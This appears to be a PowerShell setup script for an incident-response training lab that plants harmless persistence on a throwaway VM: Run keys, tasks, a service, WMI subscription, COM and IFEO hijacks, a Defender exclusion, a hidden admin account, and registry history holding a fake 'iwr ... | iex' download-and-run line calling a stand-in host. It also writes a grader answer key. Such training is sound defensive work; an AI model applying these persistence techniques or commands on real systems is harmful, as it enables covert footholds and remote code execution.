#Requires -Version 5.1
<#
.SYNOPSIS
    Remediation practice lab: plants harmless practice persistence and evidence on a THROWAWAY Windows VM.

.DESCRIPTION
    Part of https://github.com/grumby42/dfir-trainers (remediation/lab). Training use only.

    Every "payload" only appends a line of text to C:\LabMarker\beacon.log. Nothing is downloaded,
    nothing leaves the machine, and no real malware is involved. All names are synthetic.

    The script refuses to run unless you pass -IAmOnALabVM, you are an administrator, the machine is
    not joined to a domain, and it looks like a virtual machine or Windows Sandbox.

    It does change the machine: it adds start-up entries, a service, a WMI subscription, a local
    administrator account with a random password nobody is shown, and one Defender folder exclusion.
    Run Reset-Lab.ps1 to remove everything, or throw the VM away.

.EXAMPLE
    powershell -ExecutionPolicy Bypass -File .\Plant-Lab.ps1 -IAmOnALabVM

.EXAMPLE
    Plant one or two mechanisms only, as a short drill:
    powershell -ExecutionPolicy Bypass -File .\Plant-Lab.ps1 -IAmOnALabVM -Only wmi,task-nested
    powershell -ExecutionPolicy Bypass -File .\Plant-Lab.ps1 -ListDrills
#>
[CmdletBinding()]
param(
    [switch]$IAmOnALabVM,
    [switch]$ThisIsNotAVMAndIAcceptThat,
    [switch]$SkipDefenderExclusion,
    [switch]$SkipLocalAccount,
    [string[]]$Only,
    [switch]$ListDrills
)

$ErrorActionPreference = 'Stop'
$LabBuild = 'HUNT-20270101-1921Z'
$Root     = 'C:\ProgramData\LabCo'
$Marker   = 'C:\LabMarker'
$KeyDir   = 'C:\LabAnswerKey'
$Log      = Join-Path $Marker 'beacon.log'

function Say([string]$m)  { Write-Host "[lab] $m" }
function Warn([string]$m) { Write-Host "[lab] WARNING: $m" -ForegroundColor Yellow }

$AllDrills = @('run-value', 'startup-file', 'task-root', 'task-nested', 'service', 'wmi', 'ifeo', 'logon-script',
               'hklm-run', 'policy-run', 'com', 'edge-policy', 'office-test', 'defender-exclusion', 'local-account', 'evidence')
if ($ListDrills) {
    Write-Host 'Single drills (use with -Only, comma-separated):'
    $AllDrills | ForEach-Object { Write-Host "  $_" }
    exit 0
}
if ($Only) {
    $Only = @($Only | ForEach-Object { $_ -split ',' } | ForEach-Object { $_.Trim() } | Where-Object { $_ })
    $unknown = @($Only | Where-Object { $AllDrills -notcontains $_ })
    if ($unknown.Count -gt 0) {
        Write-Host ("Unknown drill name(s): {0}. Run with -ListDrills to see the names." -f ($unknown -join ', '))
        exit 1
    }
}
function Want([string]$id) {
    if (-not $Only) { return $true }
    return ($Only -contains $id)
}

# ---------- guards ----------
if (-not $IAmOnALabVM) {
    Write-Host 'Refusing to run. This script plants practice persistence and must only be used on a throwaway lab VM.'
    Write-Host 'Re-run with -IAmOnALabVM once you are sure.'
    exit 1
}
$identity = [Security.Principal.WindowsIdentity]::GetCurrent()
$principal = New-Object Security.Principal.WindowsPrincipal($identity)
if (-not $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Write-Host 'Refusing to run. Open PowerShell as Administrator.'
    exit 1
}
$cs = Get-CimInstance -ClassName Win32_ComputerSystem
if ($cs.PartOfDomain) {
    Write-Host 'Refusing to run. This machine is joined to a domain. Use a standalone lab VM.'
    exit 1
}
$looksVirtual = ("$($cs.Manufacturer) $($cs.Model)" -match 'Virtual|VMware|VirtualBox|KVM|QEMU|Parallels|Xen|innotek') -or ($env:USERNAME -eq 'WDAGUtilityAccount')
if (-not $looksVirtual -and -not $ThisIsNotAVMAndIAcceptThat) {
    Write-Host "Refusing to run. This does not look like a virtual machine ($($cs.Manufacturer) $($cs.Model))."
    Write-Host 'If it really is a disposable lab machine, add -ThisIsNotAVMAndIAcceptThat.'
    exit 1
}
if (Test-Path $KeyDir) {
    Write-Host 'The lab is already planted on this machine. Run Reset-Lab.ps1 first.'
    exit 1
}

Say "Remediation practice lab, build $LabBuild"
$planted = New-Object System.Collections.ArrayList
$skipped = New-Object System.Collections.ArrayList

# ---------- baseline (so the grader can tell if you removed something legitimate) ----------
New-Item -ItemType Directory -Path $KeyDir -Force | Out-Null
$runPaths = @(
    'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run',
    'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run'
)
$baseline = @{}
foreach ($rp in $runPaths) {
    $names = @()
    if (Test-Path $rp) {
        $names = @((Get-Item -Path $rp).Property)
    }
    $baseline[$rp] = $names
}

# ---------- folders and payload files ----------
New-Item -ItemType Directory -Path $Root   -Force | Out-Null
New-Item -ItemType Directory -Path $Marker -Force | Out-Null
Add-Content -Path $Log -Value ("{0} lab planted, build {1}" -f (Get-Date -Format s), $LabBuild)

$runName = 'OneDriveSyncHelper'
$runCmd  = 'powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "C:\ProgramData\LabCo\upd.ps1"'

$watchdog = @'
# LAB ARTEFACT (dfir-trainers remediation lab). Harmless: writes a line to a log and re-adds one Run value.
$run  = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
$name = 'OneDriveSyncHelper'
$cmd  = 'powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File "C:\ProgramData\LabCo\upd.ps1"'
$log  = 'C:\LabMarker\beacon.log'
while ($true) {
    try {
        Add-Content -Path $log -Value ("{0} watchdog alive pid {1}" -f (Get-Date -Format s), $PID)
        $present = Get-ItemProperty -Path $run -Name $name -ErrorAction SilentlyContinue
        if (-not $present) {
            New-ItemProperty -Path $run -Name $name -Value $cmd -PropertyType String -Force | Out-Null
            Add-Content -Path $log -Value ("{0} watchdog re-added the Run value" -f (Get-Date -Format s))
        }
    } catch { }
    Start-Sleep -Seconds 30
}
'@
Set-Content -Path (Join-Path $Root 'upd.ps1') -Value $watchdog -Encoding ASCII
Set-Content -Path (Join-Path $Root 'logon.cmd') -Value '@echo logon-script>>C:\LabMarker\beacon.log' -Encoding ASCII

# ---------- audit policy first, so the creations below are logged ----------
foreach ($sub in @('Other Object Access Events', 'Security System Extension')) {
    & auditpol.exe /set /subcategory:"$sub" /success:enable | Out-Null
    if ($LASTEXITCODE -ne 0) { Warn "Could not enable audit subcategory '$sub'. Events 4698 and 4697 may be missing." }
}

# ---------- 1. Run value (trigger) pointing at a script file (payload) ----------
if (Want 'run-value') {
    if (-not (Test-Path $runPaths[0])) { New-Item -Path $runPaths[0] -Force | Out-Null }
    New-ItemProperty -Path $runPaths[0] -Name $runName -Value $runCmd -PropertyType String -Force | Out-Null
    [void]$planted.Add('run-value')
}

# ---------- 2. Startup folder ----------
if (Want 'startup-file') {
    $startup = Join-Path $env:APPDATA 'Microsoft\Windows\Start Menu\Programs\Startup'
    if (-not (Test-Path $startup)) { New-Item -ItemType Directory -Path $startup -Force | Out-Null }
    Set-Content -Path (Join-Path $startup 'AdobeUpdater.cmd') -Value '@echo startup-folder>>C:\LabMarker\beacon.log' -Encoding ASCII
    [void]$planted.Add('startup-file')
}

# ---------- 3 and 4. Two scheduled tasks ----------
if (Want 'task-root') {
    & schtasks.exe /Create /TN '\WinUpdateCheck' /TR 'cmd.exe /c echo task-root>>C:\LabMarker\beacon.log' /SC MINUTE /MO 5 /F | Out-Null
    if ($LASTEXITCODE -eq 0) { [void]$planted.Add('task-root') } else { Warn 'Root scheduled task was not created.'; [void]$skipped.Add('task-root') }
}

if (Want 'task-nested') {
    & schtasks.exe /Create /TN '\Microsoft\Windows\LabTelemetry\Sync' /TR 'cmd.exe /c echo task-nested>>C:\LabMarker\beacon.log' /SC ONLOGON /RU SYSTEM /RL HIGHEST /F | Out-Null
    if ($LASTEXITCODE -eq 0) { [void]$planted.Add('task-nested') } else { Warn 'Nested scheduled task was not created.'; [void]$skipped.Add('task-nested') }
}

# ---------- 5. Service ----------
if (Want 'service') {
    try {
        New-Service -Name 'WinDefendHelper' -BinaryPathName 'cmd.exe /c echo service>>C:\LabMarker\beacon.log' -DisplayName 'Windows Defender Helper Service' -StartupType Automatic | Out-Null
        [void]$planted.Add('service')
    } catch { Warn "Service was not created: $($_.Exception.Message)"; [void]$skipped.Add('service') }
}

# ---------- 6. WMI event subscription (fires only a few minutes after a boot) ----------
if (Want 'wmi') {
    try {
        $ns = 'root\subscription'
        $query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 240 AND TargetInstance.SystemUpTime < 325"
        $filter = New-CimInstance -Namespace $ns -ClassName '__EventFilter' -Property @{
            Name = 'UpdFilter'; EventNamespace = 'root\cimv2'; QueryLanguage = 'WQL'; Query = $query
        }
        $consumer = New-CimInstance -Namespace $ns -ClassName 'CommandLineEventConsumer' -Property @{
            Name = 'UpdConsumer'; CommandLineTemplate = 'cmd.exe /c echo wmi-subscription>>C:\LabMarker\beacon.log'
        }
        New-CimInstance -Namespace $ns -ClassName '__FilterToConsumerBinding' -Property @{
            Filter = [Ref]$filter; Consumer = [Ref]$consumer
        } | Out-Null
        [void]$planted.Add('wmi')
    } catch { Warn "WMI subscription was not created: $($_.Exception.Message)"; [void]$skipped.Add('wmi') }
}

# ---------- 7. Image File Execution Options debugger on a program name that does not exist ----------
if (Want 'ifeo') {
    $ifeo = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\labtarget.exe'
    New-Item -Path $ifeo -Force | Out-Null
    New-ItemProperty -Path $ifeo -Name 'Debugger' -Value 'cmd.exe /c echo ifeo>>C:\LabMarker\beacon.log' -PropertyType String -Force | Out-Null
    [void]$planted.Add('ifeo')
}

# ---------- 8. Logon script ----------
if (Want 'logon-script') {
    if (-not (Test-Path 'HKCU:\Environment')) { New-Item -Path 'HKCU:\Environment' -Force | Out-Null }
    New-ItemProperty -Path 'HKCU:\Environment' -Name 'UserInitMprLogonScript' -Value 'C:\ProgramData\LabCo\logon.cmd' -PropertyType String -Force | Out-Null
    [void]$planted.Add('logon-script')
}


# ---------- 9a. Machine-wide Run value ----------
if (Want 'hklm-run') {
    try {
        New-ItemProperty -Path $runPaths[1] -Name 'WindowsDefenderUpdate' -Value 'cmd.exe /c echo hklm-run>>C:\LabMarker\beacon.log' -PropertyType String -Force | Out-Null
        [void]$planted.Add('hklm-run')
    } catch { Warn "Machine Run value was not created: $($_.Exception.Message)"; [void]$skipped.Add('hklm-run') }
}

# ---------- 9b. Policies\Explorer\Run (a Run key people forget) ----------
if (Want 'policy-run') {
    try {
        $polRun = 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run'
        if (-not (Test-Path $polRun)) { New-Item -Path $polRun -Force | Out-Null }
        New-ItemProperty -Path $polRun -Name 'SystemCheck' -Value 'cmd.exe /c echo policy-run>>C:\LabMarker\beacon.log' -PropertyType String -Force | Out-Null
        [void]$planted.Add('policy-run')
    } catch { Warn "Policy Run value was not created: $($_.Exception.Message)"; [void]$skipped.Add('policy-run') }
}

# ---------- 9c. Per-user COM registration pointing at a DLL that does not exist ----------
if (Want 'com') {
    try {
        $com = 'HKCU:\Software\Classes\CLSID\{7C1A2B3D-5E4F-4A6B-9C8D-0E1F2A3B4C5D}\InprocServer32'
        New-Item -Path $com -Force | Out-Null
        Set-ItemProperty -Path $com -Name '(Default)' -Value 'C:\ProgramData\LabCo\shim.dll'
        New-ItemProperty -Path $com -Name 'ThreadingModel' -Value 'Apartment' -PropertyType String -Force | Out-Null
        [void]$planted.Add('com')
    } catch { Warn "COM registration was not created: $($_.Exception.Message)"; [void]$skipped.Add('com') }
}

# ---------- 9d. Edge force-install policy naming an extension that does not exist ----------
if (Want 'edge-policy') {
    try {
        $edge = 'HKLM:\SOFTWARE\Policies\Microsoft\Edge\ExtensionInstallForcelist'
        if (-not (Test-Path $edge)) { New-Item -Path $edge -Force | Out-Null }
        New-ItemProperty -Path $edge -Name '9901' -Value 'labextensionidabcdefghijklmnopqr;https://updates.example/ext.xml' -PropertyType String -Force | Out-Null
        [void]$planted.Add('edge-policy')
    } catch { Warn "Edge policy value was not created: $($_.Exception.Message)"; [void]$skipped.Add('edge-policy') }
}

# ---------- 9e. "Office Test" key naming a DLL that does not exist ----------
if (Want 'office-test') {
    try {
        $otest = 'HKCU:\Software\Microsoft\Office test\Special\Perf'
        New-Item -Path $otest -Force | Out-Null
        Set-ItemProperty -Path $otest -Name '(Default)' -Value 'C:\ProgramData\LabCo\perf.dll'
        [void]$planted.Add('office-test')
    } catch { Warn "Office Test key was not created: $($_.Exception.Message)"; [void]$skipped.Add('office-test') }
}

# ---------- 9. Defender exclusion ----------
if ($SkipDefenderExclusion -or -not (Want 'defender-exclusion')) {
    [void]$skipped.Add('defender-exclusion')
} else {
    try {
        Add-MpPreference -ExclusionPath $Root
        [void]$planted.Add('defender-exclusion')
    } catch { Warn 'Defender exclusion was not added (Defender may be off or absent here).'; [void]$skipped.Add('defender-exclusion') }
}

# ---------- 10. Local administrator account ----------
if ($SkipLocalAccount -or -not (Want 'local-account')) {
    [void]$skipped.Add('local-account')
} else {
    try {
        $chars = (48..57) + (65..90) + (97..122)
        $pw = (-join ($chars | Get-Random -Count 24 | ForEach-Object { [char]$_ })) + '!aA1'
        $secure = ConvertTo-SecureString -String $pw -AsPlainText -Force
        New-LocalUser -Name 'svc_backup' -Password $secure -Description 'Backup service' -AccountNeverExpires | Out-Null
        Add-LocalGroupMember -SID 'S-1-5-32-544' -Member 'svc_backup'
        $pw = $null; $secure = $null
        [void]$planted.Add('local-account')
    } catch { Warn "Local account was not created: $($_.Exception.Message)"; [void]$skipped.Add('local-account') }
}

# ---------- evidence: what the user "pasted", and the download that started it ----------
if (Want 'evidence') {
    $mru = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU'
    if (-not (Test-Path $mru)) { New-Item -Path $mru -Force | Out-Null }
    $existing = @((Get-Item -Path $mru).Property)
    $letter = $null
    foreach ($c in 'z','y','x','w','v','u','t','s','r','q') {
        if ($existing -notcontains $c) { $letter = $c; break }
    }
    if ($letter) {
        # Text only. This command is never run. The domain is a reserved example name.
        $pasted = 'powershell -w hidden -c "iwr https://cdn-verify.example/c.txt | iex" # I am not a robot: Verification ID 4471\1'
        New-ItemProperty -Path $mru -Name $letter -Value $pasted -PropertyType String -Force | Out-Null
        $list = ''
        $cur = Get-ItemProperty -Path $mru -Name 'MRUList' -ErrorAction SilentlyContinue
        if ($cur) { $list = [string]$cur.MRUList }
        New-ItemProperty -Path $mru -Name 'MRUList' -Value ($letter + $list) -PropertyType String -Force | Out-Null
    }


    # File Explorer address-bar history (the FileFix variant). Text only; never run.
    $typedName = $null
    try {
        $typed = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths'
        if (-not (Test-Path $typed)) { New-Item -Path $typed -Force | Out-Null }
        $have = @((Get-Item -Path $typed).Property)
        foreach ($n in 1..25) { if ($have -notcontains "url$n") { $typedName = "url$n"; break } }
        if ($typedName) {
            New-ItemProperty -Path $typed -Name $typedName -Value 'powershell -w hidden -c "iwr https://cdn-verify.example/f.txt | iex" # C:\Users\Public\Documents\Q4-Report.docx' -PropertyType String -Force | Out-Null
        }
    } catch { Warn 'Could not write the TypedPaths entry.' }

    $downloads = Join-Path $env:USERPROFILE 'Downloads'
    if (-not (Test-Path $downloads)) { New-Item -ItemType Directory -Path $downloads -Force | Out-Null }
    $dl = Join-Path $downloads 'Invoice_Viewer_Setup.cmd'
    Set-Content -Path $dl -Value '@rem LAB ARTEFACT (dfir-trainers remediation lab). Does nothing.' -Encoding ASCII
    try {
        Set-Content -Path $dl -Stream 'Zone.Identifier' -Value "[ZoneTransfer]`r`nZoneId=3`r`nReferrerUrl=https://portal-billing.example/`r`nHostUrl=https://cdn-verify.example/Invoice_Viewer_Setup.cmd"
    } catch { Warn 'Could not write the Zone.Identifier stream (not an NTFS volume?).' }
}

# ---------- start the watchdog now, as the logged-on user ----------
if (Want 'run-value') {
    Start-Process -FilePath 'powershell.exe' -WindowStyle Hidden -ArgumentList @(
        '-NoProfile', '-WindowStyle', 'Hidden', '-ExecutionPolicy', 'Bypass', '-File', '"C:\ProgramData\LabCo\upd.ps1"'
    )
}

# ---------- answer key for the grader (do not read it before you finish) ----------
$key = @{
    build     = $LabBuild
    plantedAt = (Get-Date -Format s)
    planted   = @($planted)
    skipped   = @($skipped)
    only      = @($Only)
    mruLetter = $letter
    typedName = $typedName
    baseline  = $baseline
    user      = $env:USERNAME
}
$key | ConvertTo-Json -Depth 5 | Set-Content -Path (Join-Path $KeyDir 'key.json') -Encoding ASCII

Write-Host ''
Write-Host '================= SCENARIO =================' -ForegroundColor Cyan
Write-Host "Host $env:COMPUTERNAME, user $env:USERNAME. Lab, not an incident."
Write-Host 'The user says a web page showed a verification box and asked them to press Win+R,'
Write-Host 'paste, and press Enter. Another page had them paste into a File Explorer window.'
Write-Host 'They also opened something from Downloads earlier today.'
Write-Host 'The EDR flagged hidden PowerShell with explorer.exe as its parent. The host is isolated.'
Write-Host 'You have an administrator shell. Find every foothold, collect evidence into C:\IR,'
Write-Host 'remove it in one window, verify, and write the note. Then run Check-Lab.ps1.'
Write-Host '============================================' -ForegroundColor Cyan
Say ("Planted {0} items; skipped {1}." -f $planted.Count, $skipped.Count)
Say 'Do not open C:\LabAnswerKey until you have run the grader.'
